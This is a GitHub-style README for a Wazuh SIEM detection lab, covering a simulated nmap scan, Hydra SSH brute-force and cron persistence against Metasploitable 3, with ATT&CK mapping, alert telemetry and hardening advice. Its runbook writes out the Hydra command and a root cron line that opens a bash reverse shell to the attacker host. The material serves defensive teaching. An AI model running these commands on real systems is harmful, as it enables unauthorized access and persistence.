# Enterprise SIEM Detection & Incident Triage Lab (Wazuh)

![Wazuh](https://shields.io)
![MITRE ATT&CK](https://shields.io)
![Platform](https://shields.io)

## Executive Summary

Designed and deployed a three-node virtualized Security Operations Center (SOC) lab using **Wazuh SIEM (v4.14.11)**, **Kali Linux**, and **Metasploitable 3** to simulate, detect, and investigate a multi-stage intrusion. 

Across the Threat Hunting telemetry window, the SIEM captured **1,073 correlated events**, including **855 authentication failures** and **2 authentication successes**. Key engineering tasks included tuning real-time `inotify` File Integrity Monitoring (FIM) on `/etc/cron.d` to detect unauthorized `root` persistence with zero scan latency, extracting raw `/var/log/auth.log` forensic indicators, and documenting containment and hardening controls.

---

## Lab Architecture & Topology

The environment runs on an isolated VirtualBox NAT Network (`10.0.2.0/24`) with AMD SVM hardware virtualization enabled:

| Role | Hostname / OS | IP Address | Hardware & Configuration |
| :--- | :--- | :--- | :--- |
| **SIEM Manager & Indexer** | `wazuh-server` (Wazuh OVA v4.14.11) | `10.0.2.3` | 8 GB RAM, 4 vCPUs; ingests syslog (`TCP/1514`) and agent enrollment (`TCP/1515`); Web UI at `https://10.0.2.3` |
| **Monitored Endpoint** | `Metasploitable3` (Ubuntu 14.04.6 LTS) | `10.0.2.15` | 2 GB RAM; `wazuh-agent` v4.14.11 (Agent ID `001`) forwarding `/var/log/auth.log` and real-time `syscheck` FIM on `/etc/cron.d` |
| **Adversary Host** | `kali` (Kali Linux 2026.2) | `10.0.2.4` | 4 GB RAM, 2 vCPUs; executed Nmap enumeration, Hydra SSH brute-force, and simulated cron persistence |

![Endpoint Enrollment](screenshots/01-endpoint-enrollment.png)

---

## Attack Simulation & MITRE ATT&CK Mapping

The adversary simulation progressed through reconnaissance, credential access, and persistence phases:

| Phase | Action Performed | MITRE ATT&CK Technique |
| :--- | :--- | :--- |
| **Reconnaissance** | Active service and version scanning against target (`10.0.2.15`) | **T1046** — Network Service Discovery |
| **Credential Access** | High-velocity SSH password guessing targeting `root` via Hydra | **T1110.001** — Brute Force: Password Guessing |
| **Initial Access** | Validated SSH authentication paths | **T1021.004** — Remote Services: SSH<br>**T1078** — Valid Accounts |
| **Persistence** | Creation of a reverse-shell cron job (`/etc/cron.d/sys_update_task`) under `root` | **T1053.003** — Scheduled Task/Job: Cron |

---

## Detection Telemetry & Forensic Analysis

### 1. Summary Metrics & Triggered Rules
* **Total Events Ingested:** 1,073 SIEM hits captured in the Threat Hunting dashboard
* **Authentication Telemetry:** 855 SSH authentication failures targeting `root` and 2 successful authentication sessions
* **Compliance Frameworks Triggered:** GDPR (`IV_35.7.d`, `IV_32.2`), GPG13 (`7.8`), HIPAA (`164.312.b`)

| Rule ID | Severity | Description | Count / Context |
| :--- | :--- | :--- | :--- |
| **2502** | Level 10 | `syslog: User missed the password more than one time` | `firedtimes: 76` |
| **5710 / 5763** | Level 10 | `SSHD brute force trying to get access to the system` | Correlated threshold alert from `10.0.2.4` |
| **554 / 550 / 553** | Level 5 / 7 | `File added`, `Integrity checksum changed`, & `File deleted` | 5 `syscheck` events under `root` on `/etc/cron.d/sys_update_task` |

![Threat Hunting Dashboard](screenshots/02-threat-hunting-dashboard.png)

### 2. Raw Syslog Forensic Evidence
Inspection of the alert document details (`_index: wazuh-alerts-4.x-2026.12.08`) confirmed the source IP, target UID, and PAM authentication failure burst:

```text
Dec  8 01:44:59 metasploitable3-ub1404 sshd[6152]: PAM 3 more authentication failures; logname= uid=0 euid=0 tty=ssh ruser= rhost=10.0.2.4 user=root
```
* **Log Source:** `/var/log/auth.log`
* **Source IP:** `10.0.2.4` (Kali Adversary Host)
* **Target Agent:** `001` (`Metasploitable3` / `10.0.2.15`)

![Forensic Document Details](screenshots/03-forensic-document-details.png)

### 3. Real-Time File Integrity Monitoring (FIM)
By configuring Wazuh `syscheck` with `realtime="yes"`, the agent utilized Linux `inotify` kernel subsystems to alert immediately across the full lifecycle (`added`, `modified`, and `deleted`) of the malicious `root` cron task without waiting for a periodic scan:

![FIM Cron Persistence](screenshots/04-fim-cron-persistence.png)

---

## Reproducibility Runbook

### 1. Agent Deployment on Endpoint (`10.0.2.15`)
```bash
wget --no-check-certificate https://wazuh.com
sudo WAZUH_MANAGER='10.0.2.3' WAZUH_AGENT_NAME='Metasploitable3' dpkg -i ./wazuh-agent_4.14.11-1_amd64.deb
sudo service wazuh-agent start
```

### 2. Enable Real-Time FIM on `/etc/cron.d`
```bash
sudo sed -i 's|<syscheck>|<syscheck>\n    <directories check_all="yes" realtime="yes">/etc/cron.d</directories>|' /var/ossec/etc/ossec.conf
sudo service wazuh-agent restart
```

### 3. Adversary Simulation from Kali (`10.0.2.4`)
```bash
nmap -sV -Pn -T4 10.0.2.15
hydra -l root -P /usr/share/wordlists/metasploit/unix_passwords.txt -t 4 -f ssh://10.0.2.15
```

### 4. Simulated Cron Persistence & Cleanup on Target
```bash
echo "* * * * * root /bin/bash -i >& /dev/tcp/10.0.2.4/4444 0>&1" | sudo tee /etc/cron.d/sys_update_task
sudo rm /etc/cron.d/sys_update_task
```

---

## Containment & Remediation Recommendations

1. **Harden SSH Access:** Disable password-based authentication (`PasswordAuthentication no`) and prohibit direct root logins (`PermitRootLogin no`) in `/etc/ssh/sshd_config`.
2. **Automated Containment:** Enable Wazuh Active Response (`firewall-drop`) mapped to **Rule ID 5763** to automatically block offending source IPs at the host firewall upon brute-force detection.
3. **Restrict Cron Permissions:** Enforce strict ownership and `0600` (`root:root`) permissions on `/etc/cron.d` to prevent unauthorized privilege escalation or persistence.
